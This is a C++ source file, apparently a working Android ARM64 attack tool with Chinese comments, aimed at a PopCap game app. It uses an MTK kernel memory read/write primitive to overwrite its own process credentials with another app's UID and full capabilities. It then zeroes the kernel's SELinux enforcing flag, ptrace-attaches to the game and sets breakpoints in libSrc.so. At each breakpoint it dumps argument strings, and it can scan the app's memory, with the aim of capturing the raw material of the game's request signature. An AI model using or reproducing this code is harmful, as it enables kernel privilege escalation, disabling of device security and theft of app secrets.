// ptraceh: 提权 -> 关 SELinux -> PTRACE_ATTACH 目标进程所有线程
//          -> 在 libSrc.so 某个偏移下 BRK 断点 -> 命中即 dump 参数 -> 落盘
// 用途：在哈希函数 / RSA 入口下断点，抓出 V202 签名 s 的原料字符串。
#include <cstdio>
#include <cstring>
#include <cstdlib>
#include <cstdint>
#include <cerrno>
#include <cstdarg>
#include <ctime>
#include <unistd.h>
#include <fcntl.h>
#include <signal.h>
#include <memory>
#include <vector>
#include <string>
#include <set>
#include <sys/ptrace.h>
#include <sys/wait.h>
#include <sys/uio.h>
#include <sys/syscall.h>
#include <sys/stat.h>
#include <dirent.h>
#include "mtk_su.hpp"

#define NT_PRSTATUS_ 1
struct arm64_regs { uint64_t regs[31]; uint64_t sp; uint64_t pc; uint64_t pstate; };

static int g_log = -1;
static void LOG(const char* fmt, ...) {
    if (g_log < 0) return;
    char b[4096];
    va_list ap; va_start(ap, fmt);
    int n = vsnprintf(b, sizeof(b), fmt, ap);
    va_end(ap);
    if (n > 0) { ssize_t w = write(g_log, b, n); (void)w; }
}

static uint64_t rd64v(std::vector<uint8_t>& b, size_t o){uint64_t v=0;if(o+8<=b.size())memcpy(&v,&b[o],8);return v;}
static uint32_t rd32v(std::vector<uint8_t>& b, size_t o){uint32_t v=0;if(o+4<=b.size())memcpy(&v,&b[o],4);return v;}
static bool iskptr(uint64_t v){return v>=0xffffff8000000000ULL;}
static uint64_t va_to_phys(uint64_t va){
    if(va>=0xffffffc000000000ULL) return va-0xffffffc000000000ULL+0x40000000ULL;
    return va-0xffffff8008080000ULL+0x40080000ULL;
}

// ---------- cmdq ----------
static bool rp(MTKSu& rw, uint64_t va, uint32_t n, std::vector<uint8_t>& out) {
    for (int t = 0; t < 25; t++) {
        usleep(12000);
        auto p = std::make_unique<std::vector<uint8_t>>();
        if (rw.read_phys_public(va_to_phys(va), n, p)) { out = *p; return true; }
    }
    return false;
}static bool rp_multi(MTKSu& rw, uint64_t va, uint32_t total, std::vector<uint8_t>& out) {
    out.clear();
    for (uint32_t off = 0; off < total; off += 0x400) {
        uint32_t n = (total - off) < 0x400 ? (total - off) : 0x400;
        std::vector<uint8_t> c;
        if (!rp(rw, va + off, n, c)) return false;
        out.insert(out.end(), c.begin(), c.end());
    }
    return true;
}
static bool patch_cred(MTKSu& rw, uint32_t target_uid) {
    int mypid = getpid();
    uint32_t myuid = (uint32_t)getuid();
    char mycomm[17] = {0};
    FILE* fp = fopen("/proc/self/comm", "r");
    if (fp) { fgets(mycomm, sizeof(mycomm), fp); fclose(fp); for (char* p = mycomm; *p; p++) if (*p=='\n') *p = 0; }
    LOG("self pid=%d uid=%u comm=%s target=%u\n", mypid, myuid, mycomm, target_uid);
    std::vector<uint8_t> init;
    if (!rp_multi(rw, 0xffffff800936ed30ULL, 0x800, init)) { LOG("read init_task fail\n"); return false; }
    size_t comm_off = 0;
    for (size_t o = 0; o + 8 <= init.size(); o += 8)
        if (memcmp(&init[o], "swapper/", 8) == 0) { comm_off = o; break; }
    if (!comm_off) { LOG("comm_off fail (init size=%zu)\n", init.size()); return false; }
    uint64_t head = rd64v(init, 0x368), cur = head;
    size_t clen = strlen(mycomm);
    for (int i = 0; i < 1500 && iskptr(cur); i++) {
        uint64_t task = cur - 0x368;
        std::vector<uint8_t> pb;
        if (!rp_multi(rw, task, 0x800, pb)) { LOG("walk read fail i=%d task=0x%llx\n", i, (unsigned long long)task); return false; }
        if (memcmp(&pb[comm_off], mycomm, clen) != 0 || pb[comm_off + clen] != 0) {
            uint64_t n = rd64v(pb, 0x368); if (n == head) break; cur = n; continue;
        }
        bool pidok = false;
        for (size_t o = 0x300; o + 4 <= 0x500; o += 4)
            if (rd32v(pb, o) == (uint32_t)mypid) { pidok = true; break; }
        if (!pidok) { uint64_t n = rd64v(pb, 0x368); LOG("name match but pid miss i=%d\n", i); if (n == head) break; cur = n; continue; }
        for (size_t o = 0x300; o + 8 <= comm_off; o += 8) {
            uint64_t a = rd64v(pb, o);
            if (!iskptr(a)) continue;
            std::vector<uint8_t> c;
            if (!rp(rw, a, 0x48, c)) continue;
            uint32_t u0 = rd32v(c, 0);
            if (!u0 || u0 >= 0x10000) continue;
            bool all = true;
            for (int k = 0; k < 8; k++) if (rd32v(c, 4 + k*4) != myuid) { all = false; break; }
            if (!all) continue;
            uint64_t cp = va_to_phys(a);
            std::vector<uint8_t> nid(32);
            for (int k = 0; k < 8; k++) memcpy(nid.data() + k*4, &target_uid, 4);
            auto np = std::make_unique<std::vector<uint8_t>>(nid);
            rw.write_phys_public(cp + 4, np);
            std::vector<uint8_t> z(8, 0);
            auto zp = std::make_unique<std::vector<uint8_t>>(z);
            rw.write_phys_public(cp + 0x24, zp);
            uint64_t ones = ~0ULL; std::vector<uint8_t> cs(8); memcpy(cs.data(), &ones, 8);
            for (uint64_t off : {0x28ULL,0x30ULL,0x38ULL,0x40ULL}) {
                auto v = std::make_unique<std::vector<uint8_t>>(cs);
                rw.write_phys_public(cp + off, v);
            }
            LOG("patched cred uid=%u\n", target_uid);
            return true;
        }
    }
    return false;
}
static uint64_t ksym(const char* want) {
    FILE* k = fopen("/proc/kallsyms", "r");
    if (!k) { LOG("kallsyms open fail errno=%d\n", errno); return 0; }
    uint64_t found = 0; char line[512]; int shown = 0;
    while (fgets(line, sizeof(line), k)) {
        if (strstr(line, "selinux") && (strstr(line, "enforcing") || strstr(line, "selinux_state"))) {
            if (shown < 10) { LOG("ksym: %s", line); shown++; }
        }
        char nm[256] = {0}; unsigned long long a = 0; char ty = 0;
        if (sscanf(line, "%llx %c %255s", &a, &ty, nm) == 3 && a && !strcmp(nm, want) && !found) found = a;
    }
    fclose(k);
    LOG("ksym %s=0x%llx\n", want, (unsigned long long)found);
    return found;
}

// 把 addr 处首字节写成 0（关 enforcing），带读回校验；支持多候选
static bool try_selinux(MTKSu& rw, uint64_t addr, const char* tag) {
    std::vector<uint8_t> vb;
    if (!rp(rw, addr, 8, vb)) { LOG("%s read fail 0x%llx\n", tag, (unsigned long long)addr); return false; }
    LOG("%s 0x%llx = %02x %02x %02x %02x\n", tag, (unsigned long long)addr, vb[0], vb[1], vb[2], vb[3]);
    if (vb[0] != 1) return vb[0] == 0;
    std::vector<uint8_t> z(4, 0);
    auto zp = std::make_unique<std::vector<uint8_t>>(z);
    if (!rw.write_phys_public(va_to_phys(addr), zp)) { LOG("%s write fail\n", tag); return false; }
    std::vector<uint8_t> chk;
    if (!rp(rw, addr, 8, chk)) return false;
    LOG("%s after = %02x %02x %02x %02x\n", tag, chk[0], chk[1], chk[2], chk[3]);
    return chk[0] == 0;
}

static void selinux_off(MTKSu& rw, uint64_t fallback) {
    uint64_t a = ksym("selinux_enforcing");
    if (a && try_selinux(rw, a, "enforcing")) return;
    uint64_t b = ksym("selinux_state");
    if (b && try_selinux(rw, b, "state")) return;
    LOG("fallback addr\n");
    try_selinux(rw, fallback, "fb");
}

// ---------- helpers ----------
static int find_pid(const char* needle) {
    int self = getpid();
    for (int pid = 1; pid < 65536; pid++) {
        if (pid == self) continue;
        char p[64]; snprintf(p, sizeof(p), "/proc/%d/cmdline", pid);
        int fd = open(p, O_RDONLY);
        if (fd < 0) continue;
        char buf[512] = {0};
        ssize_t n = read(fd, buf, sizeof(buf)-1); close(fd);
        if (n <= 0) continue;
        for (ssize_t i = 0; i < n; i++) if (buf[i] == 0) buf[i] = ' ';
        if (strstr(buf, needle)) return pid;
    }
    return -1;
}
static uint64_t find_lib_base(int pid, const char* soname) {
    char p[64]; snprintf(p, sizeof(p), "/proc/%d/maps", pid);
    FILE* f = fopen(p, "r");
    if (!f) { LOG("maps fopen fail errno=%d\n", errno); return 0; }
    { char probe[400]; if (fgets(probe, sizeof(probe), f)) LOG("maps[0]=%s", probe); rewind(f); }
    uint64_t best = 0;
    char line[512];
    while (fgets(line, sizeof(line), f)) {
        if (!strstr(line, soname)) continue;
        unsigned long long st = 0, off = 0;
        if (sscanf(line, "%llx-%*x %*s %llx", &st, &off) == 2 && off == 0) { best = st; break; }
        if (!best) best = st;
    }
    fclose(f);
    return best;
}
static long peekw(pid_t pid, uint64_t addr) {
    errno = 0;
    return ptrace(PTRACE_PEEKTEXT, pid, (void*)addr, nullptr);
}
static bool pokew(pid_t pid, uint64_t addr, long val) {
    return ptrace(PTRACE_POKETEXT, pid, (void*)addr, (void*)val) == 0;
}

struct BpS {
    uint64_t addr = 0;
    uint64_t aligned = 0;
    long orig = 0;
    bool has_orig = false;
    bool installed = false;
};

static bool bp_install(pid_t pid, BpS& bp) {
    if (!bp.has_orig) {
        bp.aligned = bp.addr & ~7ULL;
        bp.orig = peekw(pid, bp.aligned);
        if (errno) return false;
        bp.has_orig = true;
    }
    long w = bp.orig;
    uint32_t* d = (uint32_t*)&w;
    size_t idx = (size_t)((bp.addr - bp.aligned) / 4) & 1;
    d[idx] = 0xD4200000u;                       // BRK #0
    if (!pokew(pid, bp.aligned, w)) return false;
    bp.installed = true;
    return true;
}
static bool bp_remove(pid_t pid, BpS& bp) {
    if (!bp.has_orig) return false;
    bool ok = pokew(pid, bp.aligned, bp.orig);
    bp.installed = false;
    return ok;
}

static bool get_regs(pid_t tid, arm64_regs& r) {
    struct iovec io = { &r, sizeof(r) };
    return ptrace(PTRACE_GETREGSET, tid, (void*)NT_PRSTATUS_, &io) == 0;
}
static bool set_regs(pid_t tid, arm64_regs& r) {
    struct iovec io = { &r, sizeof(r) };
    return ptrace(PTRACE_SETREGSET, tid, (void*)NT_PRSTATUS_, &io) == 0;
}

// ---------- dump ----------
static int g_mem = -1;
static const char* g_mapfilter = nullptr;

// ---------- 内存字符串扫描（同 uid + caps 下直接读 /proc/pid/mem） ----------
static bool sp_isprint(uint8_t c) { return c >= 0x20 && c < 0x7f; }

static void scan_strings(int pid, const char* out, size_t minlen, size_t maxlen) {
    char mp[64];
    for (int r = 0; r < 15; r++) {                 // 重找 pid：游戏重载会换 pid
        int p2 = find_pid("com.popcap.pvz2cthdbk");
        if (p2 > 0) { pid = p2; break; }
        sleep(2);
    }
    snprintf(mp, sizeof(mp), "/proc/%d/maps", pid);
    LOG("scan pid=%d\n", pid);
    FILE* fm = fopen(mp, "r");
    for (int r = 0; r < 20 && !fm; r++) { sleep(3); snprintf(mp, sizeof(mp), "/proc/%d/maps", pid); fm = fopen(mp, "r"); }
    if (!fm) { LOG("scan maps fail errno=%d pid=%d\n", errno, pid); return; }
    struct Reg { uint64_t s, e; };
    std::vector<Reg> regs;
    char line[512];
    while (fgets(line, sizeof(line), fm)) {
        unsigned long long s = 0, e = 0;
        char perms[8] = {0};
        if (sscanf(line, "%llx-%llx %7s", &s, &e, perms) != 3) continue;
        if (perms[0] != 'r') continue;
        if (g_mapfilter && *g_mapfilter && !strstr(line, g_mapfilter)) continue;
        if (e - s > (unsigned long long)512 * 1024 * 1024) continue;
        regs.push_back({(uint64_t)s, (uint64_t)e});
    }
    fclose(fm);
    LOG("scan regions=%zu\n", regs.size());

    snprintf(mp, sizeof(mp), "/proc/%d/mem", pid);
    int fd = open(mp, O_RDONLY);
    for (int r = 0; r < 20 && fd < 0; r++) { sleep(3); fd = open(mp, O_RDONLY); }
    if (fd < 0) { LOG("scan mem open fail errno=%d\n", errno); return; }
    FILE* fo = fopen(out, "w");
    if (!fo) { LOG("scan out fail\n"); close(fd); return; }

    std::set<std::string> seen;
    size_t total = 0, kept = 0;
    std::vector<uint8_t> buf(1 << 20);
    for (auto& r : regs) {
        uint64_t addr = r.s;
        while (addr < r.e) {
            size_t want = (size_t)((r.e - addr) > buf.size() ? buf.size() : (r.e - addr));
            ssize_t got = pread(fd, buf.data(), want, (off_t)addr);
            if (got <= 0) break;
            total += (size_t)got;
            size_t i = 0;
            while (i < (size_t)got) {
                if (!sp_isprint(buf[i])) { i++; continue; }
                size_t j = i;
                while (j < (size_t)got && sp_isprint(buf[j])) j++;
                size_t n = j - i;
                if (n >= minlen && n <= maxlen) {
                    std::string s((const char*)buf.data() + i, n);
                    if (seen.insert(s).second) { fprintf(fo, "%llx\t%s\n", (unsigned long long)(addr + i), s.c_str()); kept++; }
                }
                i = j;
            }
            addr += (uint64_t)got;
            if ((size_t)got < want) break;
        }
    }
    fclose(fo);
    close(fd);
    LOG("scan scanned=%zu kept=%zu -> %s\n", total, kept, out);
}

static std::set<std::string> g_seen;
static long g_hits = 0, g_maxhits = 2000;

static void hex_ascii(const uint8_t* p, size_t n, char* out, size_t outsz) {
    size_t o = 0;
    for (size_t i = 0; i < n && o + 4 < outsz; i++) {
        unsigned b = p[i];
        out[o++] = "0123456789abcdef"[b >> 4];
        out[o++] = "0123456789abcdef"[b & 15];
    }
    out[o] = 0;
}
static bool looks_ptr(uint64_t v) { return v > 0x1000 && v < 0x800000000000ULL; }

static void dump_blob(const char* tag, int tid, uint64_t addr, size_t n, const char* why) {
    if (!looks_ptr(addr) || n == 0) return;
    if (n > 512) n = 512;
    std::vector<uint8_t> buf(n);
    ssize_t got = -1;
    if (g_mem >= 0) got = pread(g_mem, buf.data(), n, (off_t)addr);
    if (got <= 0) {
        // 退路：用 PTRACE_PEEKDATA 逐字读
        size_t done = 0;
        for (; done + 8 <= n; done += 8) {
            errno = 0;
            long w = ptrace(PTRACE_PEEKDATA, tid, (void*)(addr + done), nullptr);
            if (errno) break;
            memcpy(buf.data() + done, &w, 8);
        }
        size_t rem = n - done;
        if (rem) {
            errno = 0;
            long w = ptrace(PTRACE_PEEKDATA, tid, (void*)(addr + done), nullptr);
            if (!errno) memcpy(buf.data() + done, &w, rem < 8 ? rem : 8);
        }
        got = (ssize_t)done;
        if (got <= 0) return;
    }
    std::string key = std::string(why) + ":" + std::to_string(addr) + ":" + std::to_string(got);
    char hex[2048];
    hex_ascii(buf.data(), (size_t)got, hex, sizeof(hex));
    if (!g_seen.insert(hex).second) return;
    LOG("[%s] tid=%d %s addr=0x%llx len=%zd\n", tag, tid, why, (unsigned long long)addr, got);
    LOG("  HEX %s\n", hex);
    std::string asc;
    for (ssize_t i = 0; i < got; i++) asc.push_back((buf[(size_t)i] >= 32 && buf[(size_t)i] < 127) ? (char)buf[(size_t)i] : '.');
    LOG("  ASC %s\n", asc.c_str());
}

static void on_hit(pid_t tid, const arm64_regs& r, const char* tag) {
    g_hits++;
    LOG("=== %s hit #%ld tid=%d pc=0x%llx\n", tag, g_hits, tid, (unsigned long long)r.pc);
    for (int i = 0; i < 6; i++) LOG("   x%d=0x%llx\n", i, (unsigned long long)r.regs[i]);
    // 1) 当普通 C 字符串
    for (int i = 0; i < 6; i++) {
        uint64_t p = r.regs[i];
        if (!looks_ptr(p)) continue;
        dump_blob(tag, tid, p, 256, "cstr?");
        // 2) 当 libc++ string（byte0=long 标志, [+8]=data, [+0x10]=len）
        uint8_t hdr[24] = {0}; bool okh = false;
        if (g_mem >= 0 && pread(g_mem, hdr, 24, (off_t)p) == 24) okh = true;
        else {
            for (int q = 0; q < 24; q += 8) {
                errno = 0;
                long w = ptrace(PTRACE_PEEKDATA, tid, (void*)(p + q), nullptr);
                if (errno) break;
                memcpy(hdr + q, &w, 8);
                if (q == 16) okh = true;
            }
        }
        if (okh) {
            if (hdr[0] & 1) {
                uint64_t dp = 0, ln = 0;
                memcpy(&dp, hdr + 8, 8);
                memcpy(&ln, hdr + 0x10, 8);
                if (looks_ptr(dp) && ln > 0 && ln <= 512)
                    dump_blob(tag, tid, dp, (size_t)ln, "LongStr");
            } else {
                uint32_t sl = hdr[0] >> 1;
                if (sl > 0 && sl <= 22)
                    dump_blob(tag, tid, p + 1, sl, "SsoStr");
            }
        }
    }
}

int main(int argc, char** argv) {
    static const char* g_strdump = nullptr;
    static size_t g_strmin = 10;
    static int g_strdelay = 0;
    uint32_t target_uid = 10131;
    uint64_t bp_off = 0x5754b64ULL;
    int secs = 180;
    const char* needle = "com.popcap.pvz2cthdbk";
    g_maxhits = 2000;

    g_log = open("/data/local/tmp/.ptrace", O_WRONLY | O_CREAT | O_TRUNC, 0666);
    LOG("=== ptraceh start ===\n");
    for (int i = 1; i < argc; i++) {
        if (!strcmp(argv[i], "--uid") && i+1 < argc) target_uid = (uint32_t)strtoul(argv[++i], nullptr, 0);
        else if (!strcmp(argv[i], "--off") && i+1 < argc) bp_off = strtoull(argv[++i], nullptr, 0);
        else if (!strcmp(argv[i], "--secs") && i+1 < argc) secs = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--max") && i+1 < argc) g_maxhits = atol(argv[++i]);
        else if (!strcmp(argv[i], "--proc") && i+1 < argc) needle = argv[++i];
        else if (!strcmp(argv[i], "--strdump") && i+1 < argc) g_strdump = argv[++i];
        else if (!strcmp(argv[i], "--strmin") && i+1 < argc) g_strmin = (size_t)atoi(argv[++i]);
        else if (!strcmp(argv[i], "--delay") && i+1 < argc) g_strdelay = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--map") && i+1 < argc) g_mapfilter = argv[++i];
    }
    LOG("cfg uid=%u off=0x%llx secs=%d max=%ld\n", target_uid,
        (unsigned long long)bp_off, secs, g_maxhits);

    // cmdq 的 DMA 缓冲区位置每次不同，某些位置读会一直 EFAULT。
    // 所以初始化后先探一次读，失败就 cleanup 重来，换一次分配机会。
    auto rw = std::make_unique<MTKSu>();
    bool ready = false;
    for (int attempt = 0; attempt < 8 && !ready; attempt++) {
        rw = std::make_unique<MTKSu>();
        if (!rw->initialize()) { LOG("init fail a=%d\n", attempt); usleep(150000); continue; }
        std::vector<uint8_t> probe;
        for (int t = 0; t < 3 && !ready; t++) {
            usleep(20000);
            auto p = std::make_unique<std::vector<uint8_t>>();
            if (rw->read_phys_public(va_to_phys(0xffffff800936ed30ULL), 0x400, p)) { probe = *p; ready = true; }
        }
        if (!ready) { LOG("probe fail a=%d\n", attempt); rw->cleanup(); usleep(200000); }
    }
    if (!ready) { LOG("cmdq unusable\n"); return 3; }
    LOG("cmdq ready\n");
    if (!patch_cred(*rw, target_uid)) { LOG("cred fail\n"); rw->cleanup(); return 4; }
    selinux_off(*rw, 0xffffff800967867cULL);
    rw->cleanup(); rw.reset();
    LOG("uid now=%u\n", (unsigned)getuid());
    if (getuid() != target_uid) return 5;

    // 等游戏出现（cmdq 阶段必须游戏未运行，所以这里才开始等）
    int tpid = -1;
    time_t tw = time(nullptr);
    while ((int)(time(nullptr) - tw) < 600) {
        tpid = find_pid(needle);
        if (tpid > 0) break;
        usleep(300000);
    }
    LOG("target pid=%d (waited %ds)\n", tpid, (int)(time(nullptr) - tw));
    if (tpid <= 0) return 2;
    if (g_strdump && *g_strdump) {
        if (g_strdelay > 0) { LOG("strdump wait %ds for login\n", g_strdelay); sleep((unsigned)g_strdelay); }
        LOG("strdump mode -> %s (min=%zu)\n", g_strdump, g_strmin);
        scan_strings(tpid, g_strdump, g_strmin, 300);
        if (g_log >= 0) { fsync(g_log); close(g_log); }
        return 0;
    }

    // 等 pid 真正稳定：maps 里能读到 libSrc.so 才认为拿对了进程
    {
        uint64_t b0 = 0;
        time_t tw2 = time(nullptr);
        while ((int)(time(nullptr) - tw2) < 180) {
            int np = find_pid(needle);
            if (np > 0) {
                b0 = find_lib_base(np, "libSrc.so");
                if (b0) { tpid = np; LOG("real game pid=%d base=0x%llx\n", tpid, (unsigned long long)b0); break; }
            }
            usleep(500000);
        }
        if (!b0) { LOG("game never stable\n"); return 9; }
    }
    // 等 pid 稳定（游戏启动过程中会换 pid）
    for (int i = 0; i < 40; i++) {
        usleep(300000);
        int again = find_pid(needle);
        if (again > 0 && again != tpid) { LOG("pid changed %d -> %d\n", tpid, again); tpid = again; }
        char chk[64]; snprintf(chk, sizeof(chk), "/proc/%d/stat", tpid);
        if (access(chk, F_OK) != 0) { LOG("pid %d gone\n", tpid); tpid = find_pid(needle); }
        if (i >= 3) break;
    }
    LOG("stable pid=%d\n", tpid);
    { char st[64]; snprintf(st, sizeof(st), "/proc/%d/status", tpid);
      FILE* sf = fopen(st, "r"); if (sf) { char l2[256]; while (fgets(l2, sizeof(l2), sf)) if (!strncmp(l2, "Uid:", 4) || !strncmp(l2, "CapEff", 6)) LOG("t: %s", l2); fclose(sf); } }
    { char my[64]; FILE* sf = fopen("/proc/self/status", "r");
      if (sf) { char l2[256]; while (fgets(l2, sizeof(l2), sf)) if (!strncmp(l2, "CapEff", 6) || !strncmp(l2, "Uid:", 4)) LOG("me: %s", l2); fclose(sf); } }
    char mp[64]; snprintf(mp, sizeof(mp), "/proc/%d/mem", tpid);
    for (int i = 0; i < 30 && g_mem < 0; i++) {
        g_mem = open(mp, O_RDONLY);
        if (g_mem < 0) usleep(300000);
    }
    LOG("open mem=%d errno=%d\n", g_mem, errno);

    uint64_t base = 0;
    for (int i = 0; i < 60 && !base; i++) { base = find_lib_base(tpid, "libSrc.so"); if (!base) sleep(1); }
    LOG("libSrc base=0x%llx errno=%d\n", (unsigned long long)base, errno);
    if (!base) { LOG("maps unreadable — selinux/caps 未生效\n"); return 7; }

    BpS bp; bp.addr = base + bp_off;
    LOG("bp addr=0x%llx\n", (unsigned long long)bp.addr);

    // attach all threads
    std::vector<pid_t> tids;
    {
        char tp[64]; snprintf(tp, sizeof(tp), "/proc/%d/task", tpid);
        DIR* dp = opendir(tp);
        if (dp) {
            struct dirent* de;
            while ((de = readdir(dp))) {
                if (de->d_name[0] < 48 || de->d_name[0] > 57) continue;
                tids.push_back((pid_t)atoi(de->d_name));
            }
            closedir(dp);
        }
    }
    LOG("threads=%zu\n", tids.size());
    int attached = 0;
    for (pid_t t : tids) {
        if (ptrace(PTRACE_ATTACH, t, nullptr, nullptr) == 0) {
            int st = 0; waitpid(t, &st, __WALL);
            ptrace(PTRACE_SETOPTIONS, t, nullptr, (void*)(PTRACE_O_TRACECLONE | PTRACE_O_TRACESYSGOOD));
            attached++;
        }
    }
    LOG("attached=%d\n", attached);
    if (!attached) return 8;

    if (!bp_install(tpid, bp)) { LOG("bp install fail\n"); }

    time_t t0 = time(nullptr);
    int lastreport = 0;
    while ((int)(time(nullptr) - t0) < secs && g_hits < g_maxhits) {
        for (pid_t t : tids) ptrace(PTRACE_CONT, t, nullptr, nullptr);
        int st = 0;
        pid_t w = waitpid(-1, &st, __WALL | WNOHANG);
        if (w <= 0) { usleep(2000); continue; }
        int ev = (st >> 16) & 0xff;
        if (WIFSTOPPED(st) && ev == PTRACE_EVENT_CLONE) {
            unsigned long msg = 0;
            pid_t nt = 0;
            if (ptrace(PTRACE_GETEVENTMSG, w, nullptr, (void*)&msg) == 0 && msg) {
                nt = (pid_t)msg;
                if (nt > 0) {
                    int st3 = 0; waitpid(nt, &st3, __WALL);
                    ptrace(PTRACE_SETOPTIONS, nt, nullptr, (void*)(PTRACE_O_TRACECLONE | PTRACE_O_TRACESYSGOOD));
                    tids.push_back(nt);
                    LOG("new thread %d (total %zu)\n", nt, tids.size());
                }
            }
            ptrace(PTRACE_CONT, w, nullptr, nullptr);
            continue;
        }
        if (WIFSTOPPED(st) && (WSTOPSIG(st) == SIGTRAP || WSTOPSIG(st) == SIGSTOP)) {
            arm64_regs r;
            if (get_regs(w, r)) {
                bool at_bp = (r.pc == bp.addr);
                on_hit(w, r, at_bp ? "BP" : "STOP");
                if (at_bp) {
                    bp_remove(tpid, bp);
                    r.pc = bp.addr;
                    set_regs(w, r);
                    ptrace(PTRACE_SINGLESTEP, w, nullptr, nullptr);
                    int st2 = 0; waitpid(w, &st2, __WALL);
                    bp_install(tpid, bp);
                }
            }
            ptrace(PTRACE_CONT, w, nullptr, nullptr);
        } else if (WIFEXITED(st) || WIFSIGNALED(st)) {
            LOG("tid %d gone\n", w);
        }
        if ((int)(time(nullptr) - t0) / 20 > lastreport) {
            lastreport = (int)(time(nullptr) - t0) / 20;
            LOG(".. %ds hits=%ld\n", lastreport * 20, g_hits);
        }
    }

    LOG("loop end hits=%ld\n", g_hits);
    bp_remove(tpid, bp);
    for (pid_t t : tids) ptrace(PTRACE_DETACH, t, nullptr, nullptr);
    LOG("=== ptraceh done ===\n");
    if (g_log >= 0) { fsync(g_log); close(g_log); }
    return 0;
}











